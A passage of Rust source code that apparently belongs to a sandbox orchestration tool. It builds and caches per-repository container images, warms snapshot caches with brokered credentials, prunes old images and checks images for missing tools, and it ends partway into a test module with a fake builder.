                        let repo = repo.to_path_buf();
                        tokio::spawn(async move {
                            ensure_base(backend.as_ref(), &cfg, &store, &repo, false).await;
                        });
                    }
                    row.image
                }
                None => {
                    building();
                    match ensure_base(backend.as_ref(), cfg, store, repo, false).await {
                        Ensured::Unavailable { reason } => return Err(SessionImage::aside(reason)),
                        ensured => match ensured.image() {
                            Some(image) => image.to_string(),
                            None => return Err(SessionImage::default()),
                        },
                    }
                }
            }
        }
    })
}

/// What a runtime keeps a repository's images in and makes them with.
pub struct Makers<'a> {
    kind: &'static str,
    pub store: &'a dyn ImageStore,
    /// What builds a Dockerfile, where the runtime has one.
    pub builder: Option<&'a dyn ImageBuilder>,
    /// What makes `build` steps into an image, or what the runtime lacks
    /// for them.
    pub steps: Result<&'a dyn StepsBuilder, String>,
}

impl<'a> Makers<'a> {
    /// `backend`'s, where it keeps repository images at all.
    pub fn of(backend: &'a dyn Backend) -> Option<Self> {
        Some(Self {
            kind: backend.kind(),
            store: backend.image_store()?,
            builder: backend.image_builder(),
            steps: backend.steps_builder(),
        })
    }

    /// Why `recipe` cannot be built on this runtime at all, said before
    /// anything is staged or recorded against it.
    fn lacking(&self, recipe: &Recipe) -> Option<String> {
        match recipe.steps.is_empty() {
            false => self.steps.as_ref().err().cloned(),
            true => self.builder.is_none().then(|| {
                format!(
                    "the {} runtime cannot build a Dockerfile: it has no image builder",
                    self.kind
                )
            }),
        }
    }
}

/// What a build is counted as in `tracon_image_builds_total`.
fn count_build(
    image: &str,
    repo: &Path,
    failure: Option<&BuildFailure>,
    begun: std::time::Instant,
) {
    let outcome = match failure {
        None => "built",
        Some(failure) if failure.transient => "transient",
        Some(_) => "failed",
    };
    crate::telemetry::telemetry().image_built(
        image,
        repo.file_name()
            .map(|name| name.to_string_lossy())
            .as_deref(),
        outcome,
        begun.elapsed(),
    );
}

/// Make sure the image for `repo`'s current recipe exists, building it if it
/// does not. `force` rebuilds even an image that is current, and retries a
/// recipe that already failed.
///
/// A recipe that fails is not retried on its own: every session start and
/// every check would otherwise repeat a build that takes minutes to fail the
/// same way. The last image that built keeps the repository usable meanwhile.
pub async fn ensure_base(
    backend: &dyn Backend,
    cfg: &Config,
    store: &Store,
    repo: &Path,
    force: bool,
) -> Ensured {
    let _ensuring = Ensuring::start(repo);
    let begun_ms = crate::store::now_ms();
    let ensured = resolve_base(backend, cfg, store, repo, force).await;
    settle_outcome(store, repo, begun_ms, &ensured);
    ensured
}

async fn resolve_base(
    backend: &dyn Backend,
    cfg: &Config,
    store: &Store,
    repo: &Path,
    force: bool,
) -> Ensured {
    let Some(entry) = building_entry(cfg, repo) else {
        return Ensured::Unconfigured;
    };
    if let Some(reason) = refusal(repo, &entry).await {
        return Ensured::Unavailable { reason };
    }
    let Some(makers) = Makers::of(backend) else {
        return Ensured::Unavailable {
            reason: format!("the {} runtime cannot build images", backend.kind()),
        };
    };
    // Built first: the recipe is keyed on it, and says why when it is not
    // there.
    let _ = crate::tools_image::ensure(backend, cfg, store, false).await;
    let runner = backend.runner(Vec::new());
    let commands = crate::environment::environment_for(cfg, store, Some(repo));
    let commands: Vec<String> = commands
        .checks
        .into_iter()
        .chain(commands.prepare)
        .collect();
    ensure_with(
        &makers,
        runner.as_ref(),
        cfg,
        store,
        repo,
        &entry,
        &commands,
        force,
        Some(backend),
    )
    .await
}

/// Prepare the repository's default branch in its image and snapshot the
/// result, which its runs start from (`sandbox_images::warm_after`). This is
/// the only thing that ever makes that snapshot: what is in it came from
/// source the operator already merged, through the entry's own `prepare` and
/// `egress`, so every candidate and every session can start from it without
/// inheriting anything another candidate installed. A warm-up that fails
/// leaves runs to prepare from colder.
///
/// It is also the one preparation lent the entry's `prepare_credentials`: it
/// runs source the operator merged, not a candidate's, and what it fetches
/// from a private registry is what the others then install from the cache
/// without the credential. A credential the broker will not lend stops the
/// warm-up before anything runs, rather than letting the registry refuse it.
/// Lent as environment, or with `[upstreams] preparation = "attach"` not lent
/// into the container at all: the node attaches each to the requests for its
/// declared host instead.
///
/// One warm-up at a time per repository: one asked for while another runs
/// waits, and makes nothing if that one already made the snapshot it would,
/// or failed to. Run again, without a rebuild, once the operator saves a
/// host a warm-up was refused.
pub(crate) async fn warm_base_cache(
    backend: &dyn Backend,
    cfg: &Config,
    store: &Store,
    repo: &Path,
) {
    if let Err(error) = try_warm_base_cache(backend, cfg, store, repo).await {
        tracing::warn!(repo = %repo.display(), %error, "no snapshot made");
    }
}

/// [`warm_base_cache`], saying why when nothing could be made. `Ok` when
/// there is nothing to warm, or the snapshot is made (or already was).
pub(crate) async fn try_warm_base_cache(
    backend: &dyn Backend,
    cfg: &Config,
    store: &Store,
    repo: &Path,
) -> Result<(), String> {
    let lock = warm_lock(repo);
    let seen = crate::sandbox_images::made_count(repo);
    let _warming = lock.lock().await;
    let environment = crate::environment::environment_for(cfg, store, Some(repo));
    if environment.prepare.is_empty() {
        return Ok(());
    }
    crate::tools_image::ensure(backend, cfg, store, false).await?;
    // On the tools image the line above may just have built.
    let environment = crate::environment::environment_for(cfg, store, Some(repo));
    // A repository prepared on the stock base has a snapshot too, so any
    // entry with a `prepare` is warmed.
    let Some(entry) = cfg
        .repos()
        .iter()
        .find(|entry| entry.matches(repo))
        .cloned()
    else {
        return Ok(());
    };
    if let Some(refused) = refusal(repo, &entry).await {
        return Err(format!("base cache not warmed: {refused}"));
    }
    let secrets = lend(cfg, repo, &entry)?;
    crate::sandbox_images::warm_after(backend, cfg, store, repo, &environment, &secrets, seen)
        .await
        .map(|_| ())
}

/// What the default branch's preparation is lent: the entry's
/// `prepare_credentials`, as environment or attached by the node.
fn lend(
    cfg: &Config,
    repo: &Path,
    entry: &Repo,
) -> Result<crate::environment::PrepareSecrets, String> {
    let lent = &entry.prepare_credentials;
    let upstreams = cfg.live().upstreams.clone();
    Ok(match upstreams.preparation {
        crate::config::PreparationLending::Env => crate::environment::PrepareSecrets::new(
            crate::broker::preparation_env_for(repo, lent)
                .map_err(|error| format!("prepare_credentials: {error}"))?,
        ),
        crate::config::PreparationLending::Attach => crate::environment::PrepareSecrets::attached(
            crate::broker::preparation_attachments_for(repo, lent, &upstreams)
                .map_err(|error| format!("prepare_credentials: {error}"))?,
        ),
    })
}

/// The environment a run in `repo` gets, with its image built first if the
/// entry names a Dockerfile. A build that fails leaves whatever
/// `environment_for` still resolves: the last image that built, or the
/// harness image with that said. `Err` is a repository this node refuses
/// ([`refusal`]): nothing runs for it.
pub async fn environment(
    backend: &dyn Backend,
    cfg: &Config,
    store: &Store,
    repo: Option<&Path>,
) -> Result<crate::environment::RepoEnvironment, String> {
    // Nothing runs on the bare base in place of the tools image.
    crate::tools_image::ensure(backend, cfg, store, false).await?;
    if let Some(repo) = repo {
        let repos = cfg.repos();
        if let Some(entry) = repos.iter().find(|entry| entry.matches(repo)) {
            if let Some(refused) = refusal(repo, entry).await {
                return Err(refused);
            }
        }
        ensure_base(backend, cfg, store, repo, false).await;
    }
    let mut environment = crate::environment::environment_for(cfg, store, repo);
    if let Some(repo) = repo {
        if let Some(snapshot) =
            crate::sandbox_images::snapshot_for(backend, cfg, store, repo, &environment, false)
                .await
        {
            environment.image = snapshot;
            environment.image_source = crate::sandbox_images::SNAPSHOT_SOURCE;
        }
    }
    Ok(environment)
}

/// `warm_in` warms the base cache in an image this builds, before the build
/// counts as finished and with its lock still held: a request that comes
/// during the warm-up joins this build instead of building the recipe again
/// and moving its tag off the image the warm-up, and whoever asked first,
/// were given.
#[allow(clippy::too_many_arguments)]
async fn ensure_with(
    makers: &Makers<'_>,
    runner: &dyn Runner,
    cfg: &Config,
    store: &Store,
    repo: &Path,
    entry: &Repo,
    commands: &[String],
    force: bool,
    warm_in: Option<&dyn Backend>,
) -> Ensured {
    let lock = build_lock(repo);
    let seen = finished_count(repo);
    let _building = lock.lock().await;
    let repo_path = repo.to_string_lossy();
    let ready = match store.ready_repo_image(&repo_path, BASE) {
        Ok(ready) => ready,
        Err(error) => {
            return Ensured::Unavailable {
                reason: error.to_string(),
            }
        }
    };
    // An image the runtime pruned is not one a run can use. One a registry
    // could not be asked about is used as it stands.
    let presence = match &ready {
        Some(row) => makers.store.presence(&row.image).await,
        None => Presence::Absent,
    };
    let standing = ready.filter(|_| presence != Presence::Absent);
    let fallback = |error: String| match &standing {
        Some(row) => Ensured::Stale {
            using: row.image.clone(),
            error,
        },
        None => Ensured::Unavailable { reason: error },
    };
    let recipe = match recipe(cfg, repo, entry, &RunAs::sandbox()).await {
        Ok(recipe) => recipe,
        Err(error) => return fallback(error),
    };
    // A build of this same recipe finished while this request waited for the
    // lock: forced or not, it joins that one. Building it again would make a
    // second image of the same recipe, which BuildKit does not reproduce
    // byte for byte, and pin it under a cache warmed in the first.
    if let Some(ensured) = joined(repo, &recipe.hash, seen) {
        return ensured;
    }
    // A trial the operator allowed may already have built this recipe.
    let mut tried = None;
    if !force {
        if let Some(row) = standing
            .as_ref()
            .filter(|row| row.recipe_hash == recipe.hash)
        {
            return Ensured::Current(row.image.clone());
        }
        if presence == Presence::Unknown {
            return fallback(
                "the image builder could not say whether the repository's image is still there; \
                 it is used as it stands and not rebuilt until it can"
                    .into(),
            );
        }
        tried = built_for_trial(makers.store, store, repo, &recipe.hash).await;
        let latest = store.latest_repo_image(&repo_path, BASE).ok().flatten();
        if let Some(failed) = latest.filter(|row| {
            tried.is_none() && row.status == "failed" && row.recipe_hash == recipe.hash
        }) {
            return fallback(format!("{}; `tracon repo build` tries again", failed.error));
        }
    }
    // A builder that cannot build says so before a tree is staged or a build
    // is recorded against the recipe.
    // One that could not a moment ago is left alone for a while, unless
    // the operator asks.
    if tried.is_none() {
        if !force {
            if let Some(why) = cooling(repo, &recipe.hash) {
                return fallback(why);
            }
        }
        if let Some(why) = makers.lacking(&recipe) {
            return fallback(why);
        }
        if let Some(why) = makers.store.unavailable().await {
            return fallback(cool(repo, &recipe.hash, &why));
        }
    }
    let started = RepoImageStart {
        repo_path: &repo_path,
        kind: BASE,
        recipe_hash: &recipe.hash,
        source_ref: &recipe.source_ref,
        source_commit: &recipe.source_commit,
        parent_image: "",
    };
    let id = match store.start_repo_image(&started) {
        Ok(id) => id,
        Err(error) => return fallback(error.to_string()),
    };
    let built = match tried {
        Some(tried) => Ok(tried),
        None => {
            tracing::info!(repo = %repo.display(), recipe = %recipe.hash, "building repository image");
            build(makers, cfg, store, repo, &recipe, &id).await
        }
    };
    match built {
        Ok(built) => {
            let warnings = missing_tools(runner, &built.image.image, commands).await;
            let _ = store.finish_repo_image(
                &id,
                Ok(&built.image.image),
                &built.image.log_tail,
                &warnings,
            );
            let _ = store.set_repo_image_parent(&id, &built.source);
            if !recipe.tools_image.is_empty() {
                let _ = store.set_repo_image_tools(&id, &recipe.tools_image);
            }
            warm(repo, &recipe.hash);
            supersede(makers.store, store, repo, BASE).await;
            if let Some(backend) = warm_in {
                let _settling = Settling::start(repo, &recipe.hash);
                warm_base_cache(backend, cfg, store, repo).await;
            }
            let ensured = Ensured::Rebuilt(built.image.image);
            record_finished(repo, &recipe.hash, &ensured);
            ensured
        }
        Err(failure) => {
            tracing::warn!(repo = %repo.display(), error = %failure.error, "repository image build failed");
            settle_failure(store, &id, &failure);
            let ensured = match failure.transient {
                true => fallback(cool(repo, &recipe.hash, &failure.error)),
                false => fallback(failure.error),
            };
            record_finished(repo, &recipe.hash, &ensured);
            ensured
        }
    }
}

/// Record a build that failed. One the builder failed (`transient`) is
/// dropped instead of recorded: it says nothing about the recipe, and a
/// recorded failure would stand against the recipe until the operator asked
/// again.
fn settle_failure(store: &Store, id: &str, failure: &BuildFailure) {
    let _ = match failure.transient {
        true => store.abandon_repo_image(id),
        false => store.finish_repo_image(id, Err(&failure.error), &failure.log_tail, &[]),
    };
}

/// Remove what a finished build of `kind` superseded: the build before it,
/// or, for a builder that keeps a previous generation (a registry a pod may
/// still be about to pull from), the build before that. Nothing a kept build
/// of any kind still names is removed, as its image or as the image it
/// stands on, and nothing this node did not build: a snapshot's image is
/// removed with it only when it is a repository image of this node's, never
/// the stock base.
pub(crate) async fn supersede(images: &dyn ImageStore, store: &Store, repo: &Path, kind: &str) {
    let depth = match images.retains_previous() {
        true => 2,
        false => 1,
    };
    let Ok(rows) = store.ready_repo_images(&repo.to_string_lossy()) else {
        return;
    };
    let mut seen: HashMap<&str, usize> = HashMap::new();
    let mut kept: std::collections::HashSet<&str> = Default::default();
    let mut kept_recipes: std::collections::HashSet<&str> = Default::default();
    let mut victim = None;
    for row in &rows {
        let count = seen.entry(row.kind.as_str()).or_default();
        if *count < depth {
            kept.insert(row.image.as_str());
            kept.insert(row.parent_image.as_str());
            if row.kind == BASE || row.kind == TRIAL {
                kept_recipes.insert(row.recipe_hash.as_str());
            }
        } else if *count == depth && row.kind == kind {
            victim = Some(row);
        }
        *count += 1;
    }
    let Some(victim) = victim else {
        crate::tools_image::supersede(images, store, None).await;
        return;
    };
    let mut doomed = vec![victim.image.clone()];
    if victim.kind == BASE || victim.kind == TRIAL {
        doomed.extend(source_of(repo, victim, &kept_recipes));
    } else {
        let parent = store
            .repo_image_built_as(&victim.parent_image)
            .ok()
            .flatten()
            .filter(|parent| parent.kind == BASE || parent.kind == TRIAL);
        if let Some(parent) = parent {
            doomed.push(parent.image.clone());
            doomed.extend(source_of(repo, &parent, &kept_recipes));
        }
    }
    for image in doomed {
        if !image.is_empty() && !kept.contains(image.as_str()) {
            images.remove(&image).await;
        }
    }
    // This build may have moved the last thing off an older tools image.
    crate::tools_image::supersede(images, store, None).await;
}

/// The image a repository image was built from under the node's layer: by
/// the digest recorded with it, or, for a build from before that was
/// recorded, by its tag, unless a kept build of the same recipe has since
/// moved that tag onto its own.
fn source_of(
    repo: &Path,
    row: &crate::store::RepoImageRow,
    kept_recipes: &std::collections::HashSet<&str>,
) -> Option<String> {
    if !row.parent_image.is_empty() {
        return Some(row.parent_image.clone());
    }
    (!kept_recipes.contains(row.recipe_hash.as_str()))
        .then(|| legacy_source_tag(repo, &row.recipe_hash))
}

/// The image a trial built from `recipe_hash`, if the runtime still holds it.
async fn built_for_trial(
    images: &dyn ImageStore,
    store: &Store,
    repo: &Path,
    recipe_hash: &str,
) -> Option<Built> {
    let row = store
        .ready_repo_image(&repo.to_string_lossy(), TRIAL)
        .ok()
        .flatten()
        .filter(|row| row.recipe_hash == recipe_hash)?;
    (images.presence(&row.image).await != Presence::Absent).then_some(Built {
        image: BuiltImage {
            image: row.image,
            log_tail: row.log_tail,
        },
        source: row.parent_image,
    })
}

/// An image this node already built from `recipe_hash`, which a trial of the
/// same Dockerfile and context runs in without building anything: the
/// repository's own, or one an earlier trial built.
pub async fn already_built(
    images: &dyn ImageStore,
    store: &Store,
    repo: &Path,
    recipe_hash: &str,
) -> Option<String> {
    let base = store
        .ready_repo_image(&repo.to_string_lossy(), BASE)
        .ok()
        .flatten()
        .filter(|row| row.recipe_hash == recipe_hash);
    if let Some(row) = base {
        if images.presence(&row.image).await != Presence::Absent {
            return Some(row.image);
        }
    }
    built_for_trial(images, store, repo, recipe_hash)
        .await
        .map(|built| built.image.image)
}

/// Build `recipe` for a trial of a drafted entry, exactly as `ensure_base`
/// would build it, and record it as the repository's `TRIAL` image. Nothing
/// runs a repository's checks or sessions in it; an entry with this recipe
/// adopts it later rather than building it again.
///
/// A build runs with the network, outside the boundary, so only a trial the
/// operator allowed calls this. Only the newest trial image is kept.
pub async fn build_for_trial(
    makers: &Makers<'_>,
    cfg: &Config,
    store: &Store,
    repo: &Path,
    recipe: &Recipe,
) -> Result<BuiltImage, BuildFailure> {
    let failed = |error: String| BuildFailure {
        error,
        log_tail: String::new(),
        ..Default::default()
    };
    let lock = build_lock(repo);
    let _building = lock.lock().await;
    // Built while this waited for the lock: by an earlier trial, or by the
    // repository's own entry.
    if let Some(image) = already_built(makers.store, store, repo, &recipe.hash).await {
        return Ok(BuiltImage {
            image,
            log_tail: String::new(),
        });
    }
    if let Some(why) = makers.lacking(recipe) {
        return Err(failed(why));
    }
    if let Some(why) = makers.store.unavailable().await {
        return Err(BuildFailure::transient(why));
    }
    let repo_path = repo.to_string_lossy();
    let started = RepoImageStart {
        repo_path: &repo_path,
        kind: TRIAL,
        recipe_hash: &recipe.hash,
        source_ref: &recipe.source_ref,
        source_commit: &recipe.source_commit,
        parent_image: "",
    };
    let id = store
        .start_repo_image(&started)
        .map_err(|error| failed(error.to_string()))?;
    tracing::info!(repo = %repo.display(), recipe = %recipe.hash, "building repository image for a trial");
    match build(makers, cfg, store, repo, recipe, &id).await {
        Ok(built) => {
            let _ =
                store.finish_repo_image(&id, Ok(&built.image.image), &built.image.log_tail, &[]);
            let _ = store.set_repo_image_parent(&id, &built.source);
            if !recipe.tools_image.is_empty() {
                let _ = store.set_repo_image_tools(&id, &recipe.tools_image);
            }
            // The trial image this replaces, unless the repository's own
            // entry has since adopted it: an adopted image is a kept build's.
            supersede(makers.store, store, repo, TRIAL).await;
            Ok(built.image)
        }
        Err(failure) => {
            tracing::warn!(repo = %repo.display(), error = %failure.error, "trial image build failed");
            settle_failure(store, &id, &failure);
            Err(failure)
        }
    }
}

/// A directory to stage one build in, where the builder wants it.
pub(crate) fn stage_dir(images: &dyn ImageStore) -> std::io::Result<tempfile::TempDir> {
    match images.scratch_dir() {
        Some(scratch) => {
            std::fs::create_dir_all(&scratch)?;
            tempfile::tempdir_in(scratch)
        }
        None => tempfile::tempdir(),
    }
}

/// The image a build of `recipe_hash` recorded as `build` is built from,
/// under the node's layer.
fn source_tag(repo: &Path, recipe_hash: &str, build: &str) -> String {
    build_tag(&format!("{}-src", image_name(repo)), recipe_hash, build)
}

/// The tag every build of `recipe_hash` shared before each build had its
/// own, which a build from then that recorded no source image is found by.
fn legacy_source_tag(repo: &Path, recipe_hash: &str) -> String {
    format!(
        "{}-src:{}",
        image_name(repo),
        &recipe_hash[..recipe_hash.len().min(12)]
    )
}

/// What `build` produced: the repository's image, and the image built from
/// its Dockerfile that the node's layer stands on.
struct Built {
    image: BuiltImage,
    source: String,
}

/// Build the repository's own image from its default branch, then the node's
/// layer over it. The context is materialized from Git objects into a
/// directory of the node's; nothing the working tree holds is in it. `id`
/// is the row the build is recorded as, which its tags carry
/// ([`build_tag`]).
async fn build(
    makers: &Makers<'_>,
    cfg: &Config,
    store: &Store,
    repo: &Path,
    recipe: &Recipe,
    id: &str,
) -> Result<Built, BuildFailure> {
    let begun = std::time::Instant::now();
    let lacking = |why: String| BuildFailure {
        error: why,
        ..Default::default()
    };
    let built = match (recipe.steps.is_empty(), makers.builder, &makers.steps) {
        (true, Some(builder), _) => {
            build_base(makers.store, builder, cfg, store, repo, recipe, id).await
        }
        (false, _, Ok(steps)) => build_steps(makers.store, *steps, repo, recipe, id).await,
        _ => Err(lacking(makers.lacking(recipe).unwrap_or_default())),
    };
    count_build(BASE, repo, built.as_ref().err(), begun);
    built.map_err(crate::gc::with_disk_full_hint)
}

async fn build_base(
    images: &dyn ImageStore,
    builder: &dyn ImageBuilder,
    cfg: &Config,
    store: &Store,
    repo: &Path,
    recipe: &Recipe,
    id: &str,
) -> Result<Built, BuildFailure> {
    let staged = |error: String| BuildFailure {
        error,
        log_tail: String::new(),
        ..Default::default()
    };
    let dir = repo.to_string_lossy();
    let stage = stage_dir(images).map_err(|e| staged(e.to_string()))?;
    let dockerfile = crate::review::blob(
        &dir,
        &format!("{}:{}", recipe.source_commit, recipe.dockerfile),
    )
    .await
    .map_err(|e| staged(e.to_string()))?;
    let containerfile = stage.path().join("Containerfile");
    let base = match recipe.tools_image.is_empty() {
        true => crate::sandbox_images::active_base(),
        false => Some(recipe.tools_image.clone()),
    };
    let dockerfile = match base {
        Some(base) => with_base_arg(&dockerfile, &base),
        None => dockerfile,
    };
    std::fs::write(&containerfile, dockerfile).map_err(|e| staged(e.to_string()))?;
    let scratch = images.scratch_dir().unwrap_or_else(std::env::temp_dir);
    let context = crate::review::snapshot_candidate_in(
        &scratch,
        &dir,
        &recipe.context_tree,
        cfg.live().supervision.max_snapshot_bytes,
    )
    .await
    .map_err(|e| staged(format!("build context: {e}")))?;
    let labels = build_labels(&recipe.hash);
    let source = builder
        .build(ImageBuild {
            tag: &source_tag(repo, &recipe.hash, id),
            containerfile: &containerfile,
            context: &context.root,
            labels: &labels,
            timeout: BUILD_TIMEOUT,
        })
        .await?;

    let layer = stage.path().join("Normalised.Containerfile");
    std::fs::write(&layer, normalised(&source.image, &RunAs::sandbox()))
        .map_err(|e| staged(e.to_string()))?;
    let empty = stage.path().join("empty");
    std::fs::create_dir_all(&empty).map_err(|e| staged(e.to_string()))?;
    let built = match builder
        .build(ImageBuild {
            tag: &build_tag(&image_name(repo), &recipe.hash, id),
            containerfile: &layer,
            context: &empty,
            labels: &labels,
            timeout: BUILD_TIMEOUT,
        })
        .await
    {
        Ok(built) => built,
        Err(failure) => {
            // Nothing will stand on it, unless a build that stands already
            // does: a cached rebuild can produce the very same source image.
            let stands = store
                .ready_repo_images(&repo.to_string_lossy())
                .map(|rows| rows.iter().any(|row| row.parent_image == source.image))
                .unwrap_or(true);
            if !stands {
                images.remove(&source.image).await;
            }
            return Err(failure);
        }
    };
    // The repository's own build is the one worth reading; the layer over it
    // prints a few lines at most.
    Ok(Built {
        image: BuiltImage {
            image: built.image,
            log_tail: source.log_tail,
        },
        source: source.image,
    })
}

/// `dockerfile` with the pinned stock base declared ahead of its first
/// `FROM`, so `FROM ${TRACON_SANDBOX_BASE}` builds on it. After any parser
/// directives, which must stay first.
fn with_base_arg(dockerfile: &[u8], base: &str) -> Vec<u8> {
    let text = String::from_utf8_lossy(dockerfile);
    let mut at = 0;
    for line in text.split_inclusive('\n') {
        let directive = line
            .trim()
            .strip_prefix('#')
            .map(|rest| {
                let rest = rest.trim_start().to_ascii_lowercase();
                ["syntax", "escape", "check"].iter().any(|name| {
                    rest.strip_prefix(name)
                        .is_some_and(|after| after.trim_start().starts_with('='))
                })
            })
            .unwrap_or(false);
        if !directive {
            break;
        }
        at += line.len();
    }
    let mut out = text[..at].to_string();
    if !out.is_empty() && !out.ends_with('\n') {
        out.push('\n');
    }
    out.push_str(&format!("ARG {}={base}\n", crate::sandbox_images::BASE_ARG));
    out.push_str(&text[at..]);
    out.into_bytes()
}

/// Bumped when `steps_containerfile` changes what it writes, so every
/// repository built from steps is built again.
const STEPS_SCHEME: &str = "steps-2";

/// Why an entry's `build` steps have no recipe yet.
const STEPS_UNPINNED: &str = "build steps stand on the stock sandbox base, which this node \
     has not pinned yet: it pins it when the boundary converges";

/// The recipe of an entry's `build` steps on `base`, the pinned stock base.
/// What the image is built from is the base and the steps alone (there is no
/// build context), and the hosts the steps may reach: a host added after a
/// build failed for want of it is a new recipe, built without being asked.
async fn steps_recipe(repo: &Path, entry: &Repo, base: &str) -> Result<Recipe, String> {
    let steps_egress = entry.egress_hosts()?;
    let mut hash = Sha256::new();
    let mut part = |text: &str| {
        hash.update(text.as_bytes());
        hash.update([0]);
    };
    part(STEPS_SCHEME);
    part(base);
    part("build");
    for step in &entry.build {
        part(step);
    }
    part("egress");
    for host in &steps_egress {
        part(host);
    }
    // Recorded with the build, not part of it: a repository with no commit
    // yet still has an image.
    let (source_ref, source_commit) = default_commit(repo).await.unwrap_or_default();
    Ok(Recipe {
        dockerfile: String::new(),
        context: String::new(),
        source_ref,
        source_commit,
        context_tree: String::new(),
        hash: hex::encode(hash.finalize()),
        steps: entry.build.clone(),
        steps_base: base.to_string(),
        steps_egress,
        tools_image: String::new(),
    })
}

/// The Containerfile `steps` are built from where a builder builds them
/// (a runtime whose builder does not runs them in a sandbox as this has
/// them, `driver::build_steps`): each a `RUN` of its own as root, so a
/// failure names the step, in exec form so a step's quotes and newlines
/// reach the shell as written; then back to the base's own user, home and
/// directory, as every sandbox runs. The steps run with root's own home, so
/// a tool that writes under `$HOME` (`uv`'s cache, say) leaves nothing root
/// owns in the harness's.
pub(crate) fn steps_containerfile(base: &str, steps: &[String]) -> String {
    let mut out = format!("FROM {base}\nUSER 0:0\nENV HOME=/root\n");
    for step in steps {
        let argv = serde_json::json!(["/bin/sh", "-ec", step]);
        out.push_str(&format!("RUN {argv}\n"));
    }
    out.push_str(&format!(
        "USER {}\nENV HOME={}\nWORKDIR /work\n",
        crate::sandbox_images::USER,
        crate::sandbox_images::HOME
    ));
    out
}

/// Build the repository's image from its `build` steps: one image, the base
/// and the steps, with nothing layered over it. The steps reach only the
/// recipe's hosts, where the runtime can hold them to that.
async fn build_steps(
    images: &dyn ImageStore,
    builder: &dyn StepsBuilder,
    repo: &Path,
    recipe: &Recipe,
    id: &str,
) -> Result<Built, BuildFailure> {
    let staged = |error: String| BuildFailure {
        error,
        log_tail: String::new(),
        ..Default::default()
    };
    let stage = stage_dir(images).map_err(|e| staged(e.to_string()))?;
    let containerfile = stage.path().join("Steps.Containerfile");
    std::fs::write(
        &containerfile,
        steps_containerfile(&recipe.steps_base, &recipe.steps),
    )
    .map_err(|e| staged(e.to_string()))?;
    let empty = stage.path().join("empty");
    std::fs::create_dir_all(&empty).map_err(|e| staged(e.to_string()))?;
    let built = builder
        .build_steps(
            ImageBuild {
                tag: &build_tag(&image_name(repo), &recipe.hash, id),
                containerfile: &containerfile,
                context: &empty,
                labels: &build_labels(&recipe.hash),
                timeout: BUILD_TIMEOUT,
            },
            &crate::boundary::StepsBuild {
                base: &recipe.steps_base,
                steps: &recipe.steps,
                hosts: &recipe.steps_egress,
            },
        )
        .await?;
    // No source image: the base is not this node's to remove with it.
    Ok(Built {
        image: built,
        source: String::new(),
    })
}

/// The commands whose first word the image has no tool for, so the operator
/// hears it when the image is built rather than from a check that could not
/// run. A probe that cannot run says nothing.
async fn missing_tools(runner: &dyn Runner, image: &str, commands: &[String]) -> Vec<String> {
    let mut tools: Vec<&str> = Vec::new();
    for command in commands {
        // An assignment or a path is not a tool the image is expected to hold.
        match command.split_whitespace().next() {
            Some(word) if !word.contains(['=', '/']) && !tools.contains(&word) => tools.push(word),
            _ => {}
        }
    }
    if tools.is_empty() {
        return Vec::new();
    }
    let mut argv: Vec<String> = [
        "sh",
        "-lc",
        "for tool in \"$@\"; do command -v \"$tool\" >/dev/null 2>&1 || echo \"$tool\"; done",
        "sh",
    ]
    .map(String::from)
    .to_vec();
    argv.extend(tools.iter().map(|tool| tool.to_string()));
    let out = runner
        .run_probe(RunnerCommand {
            argv,
            image: Some(image.to_string()),
            name: crate::config::resource_name(&format!("probe-{}", uuid::Uuid::now_v7().simple())),
            labels: crate::runner::RunLabels::of(crate::runner::RunKind::Probe),
            ..Default::default()
        })
        .await;
    let Ok(out) = out else {
        return Vec::new();
    };
    let missing = String::from_utf8_lossy(&out.stdout);
    commands
        .iter()
        .filter(|command| {
            command
                .split_whitespace()
                .next()
                .is_some_and(|word| missing.lines().any(|line| line.trim() == word))
        })
        .cloned()
        .collect()
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::runner::local::LocalRunner;
    use async_trait::async_trait;

    /// Records what it was asked to build and reads the Containerfile and
    /// context while they still exist, as a real build would.
    #[derive(Default)]
    struct FakeBuilder {
        builds: StdMutex<Vec<(String, String, Vec<String>)>>,
        removed: StdMutex<Vec<String>>,
        fail: StdMutex<bool>,
        /// What a failing build's log ends with, where not the default.
        fail_log: StdMutex<Option<String>>,
        pruned: StdMutex<bool>,
        /// Fail as a builder that cannot build, not as a recipe.
        broken: StdMutex<bool>,
        /// What `unavailable` says.
        down: StdMutex<Option<String>>,
        /// Whether the store can be asked about images.
        unknown: StdMutex<bool>,
        /// Stand for a runtime with no builder at all: `image_builder` is
        /// None for the backend that holds it.
        absent: StdMutex<bool>,
        /// Keep a previous generation, as a registry does.
        retains: bool,
        /// Give the same build the same digest every time, as a cache does.
        same_digest: bool,
        /// Fail every build from this many builds on.
        fail_from: StdMutex<Option<usize>>,
        /// Find no image by tag, as a registry that holds none.
        missing: StdMutex<bool>,
        /// Take this long over every build, as a real one does.
        slow: StdMutex<Option<Duration>>,
        /// How many warm-ups `Pulling` imported a tree for, and how long
        /// each import takes.
        warms: StdMutex<usize>,
        warming: Option<Duration>,
        /// The hosts each build held to an egress grant was given.
        egress: StdMutex<Vec<Vec<String>>>,
        /// Model an image store's tags: `name:tag` names the image last
        /// built under it, and `name@sha256:…` resolves only while a tag of
        /// that name still names the image, as Podman's does.
        tagged: bool,
        tags: StdMutex<HashMap<String, String>>,
    }

    impl FakeBuilder {
        /// Whether the modelled store still resolves `image`.
        fn resolves(&self, image: &str) -> bool {
            let tags = self.tags.lock().unwrap();
            match image.contains('@') {
                true => tags.values().any(|pinned| pinned == image),
                false => tags.contains_key(image),
            }
        }
    }

    #[async_trait]
    impl ImageBuilder for FakeBuilder {
        async fn build_with_egress(
            &self,
            build: ImageBuild<'_>,
            hosts: &[String],
        ) -> Result<BuiltImage, BuildFailure> {
            self.egress.lock().unwrap().push(hosts.to_vec());
            self.build(build).await
        }
        async fn build(&self, build: ImageBuild<'_>) -> Result<BuiltImage, BuildFailure> {
            let slow = *self.slow.lock().unwrap();
            if let Some(slow) = slow {
                tokio::time::sleep(slow).await;
            }
            if *self.broken.lock().unwrap() {
                return Err(BuildFailure::transient("buildkitd did not answer"));
            }
            let failing = (*self.fail_from.lock().unwrap())
                .is_some_and(|from| self.builds.lock().unwrap().len() >= from);
            if failing {
                return Err(BuildFailure {
                    error: "the layer did not build".into(),
                    ..Default::default()
                });
            }
            if *self.fail.lock().unwrap() {
                return Err(BuildFailure {
                    error: "podman build exited 1".into(),
                    log_tail: self
                        .fail_log
                        .lock()
                        .unwrap()
                        .clone()
                        .unwrap_or_else(|| "Error: no such package".into()),
                    ..Default::default()
                });
            }
            let text = std::fs::read_to_string(build.containerfile).unwrap();
